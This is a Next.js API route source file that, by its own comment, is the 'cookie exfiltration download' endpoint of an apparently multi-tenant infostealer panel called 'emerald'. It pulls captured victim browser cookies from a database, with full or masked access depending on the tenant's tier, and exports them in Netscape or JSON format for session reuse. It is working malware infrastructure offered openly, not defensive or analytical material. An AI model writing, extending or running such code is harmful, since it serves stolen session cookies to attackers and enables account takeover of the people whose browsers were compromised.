import { apiUser, json, unauthorized } from "@/lib/api";
import { db } from "@/lib/db";
import { dataOwnerId } from "@/lib/operator";
import { isMasked, fakeCookies } from "@/lib/visibility";
import { cookiesToJson, cookiesToNetscape, type CookieLike } from "@/lib/cookie-format";

export const dynamic = "force-dynamic";

/**
 * Cookie exfiltration download. FULL tenants receive the whole cookie archive, MASKED tenants the
 * five newest real cookies. Only when nothing has been captured yet do we fall back to samples.
 */
export async function GET(req: Request) {
  const user = await apiUser();
  if (!user) return unauthorized();
  const url = new URL(req.url);
  const sessionId = url.searchParams.get("session") || "";
  const format = url.searchParams.get("format") === "json" ? "json" : "netscape";
  const ownerId = await dataOwnerId();
  const masked = isMasked(user);
  const limit = masked ? 5 : 50000;

  const rows = await db.logEntry.findMany({
    where: {
      ownerId,
      category: "cookies",
      ...(sessionId ? { sessionId } : {}),
    },
    include: { session: { select: { hostname: true } } },
    orderBy: { createdAt: "desc" },
    take: limit,
  });

  const seen = new Set<string>();
  const cookies: CookieLike[] = [];
  for (const r of rows) {
    const d = r.data as Record<string, unknown>;
    const key = `${d.domain}|${d.name}`.toLowerCase();
    if (seen.has(key)) continue;
    seen.add(key);
    cookies.push({
      domain: String(d.domain ?? ""),
      name: String(d.name ?? ""),
      value: String(d.value ?? ""),
      path: String(d.path ?? "/"),
      secure: d.secure !== false,
      httpOnly: Boolean(d.httpOnly),
      expires: (d.expires as string | number | undefined) ?? 0,
    });
  }
  if (cookies.length === 0) cookies.push(...(fakeCookies(user.id) as CookieLike[]));
  const host = rows[0]?.session.hostname ?? "emerald";
  const body = format === "json" ? cookiesToJson(cookies, host) : cookiesToNetscape(cookies, host);
  const stamp = new Date().toISOString().slice(0, 10);
  return new Response(body, {
    headers: {
      "content-type": format === "json" ? "application/json" : "text/plain; charset=utf-8",
      "content-disposition": `attachment; filename="emerald-cookies-${sessionId ? `${sessionId.slice(-6)}-` : ""}${stamp}.${format === "json" ? "json" : "txt"}"`,
      "cache-control": "no-store",
    },
  });
}
